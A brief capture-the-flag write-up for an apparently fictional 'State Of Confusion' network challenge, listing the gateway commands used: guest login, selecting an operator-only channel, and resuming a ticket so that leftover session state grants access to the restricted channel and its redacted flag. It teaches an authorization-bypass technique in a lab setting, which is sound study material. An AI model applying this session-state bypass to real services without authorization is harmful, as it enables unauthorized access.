---
title: "State Of Confusion — IMBank CTF Writeup"
description: "State Of Confusion — IMBank 2026 network security writeup."
category: "CTF Writeup"
tags: [imbank, ctf, network-security]
date: 2026-10-31
published: false
status: archive
---

| | |
|---|---|
| **Category** | Network Security |
| **Flag** | `flag{REDACTED}` |

Enumerate the gateway and inspect its banner:

HELP
SHOW BANNER

Negotiate the required protocol:

HELLO MUX/2

Discover and use the laboratory guest profile:

SHOW USERS
LOGIN guest guest

Save the returned ticket. Enumerate the channels:

LIST CHANNELS

Attempt to select the operator-only channel:

SELECT CONTROL_CHANNEL

The gateway denies access and clears authentication, but the selected channel remains in session state. Confirm that state:

STATUS

Resume the original ticket:

RESUME ORIGINAL_TICKET

Read the still-selected restricted channel:

READ

The response contains the flag.

flag{REDACTED}
======================================================================
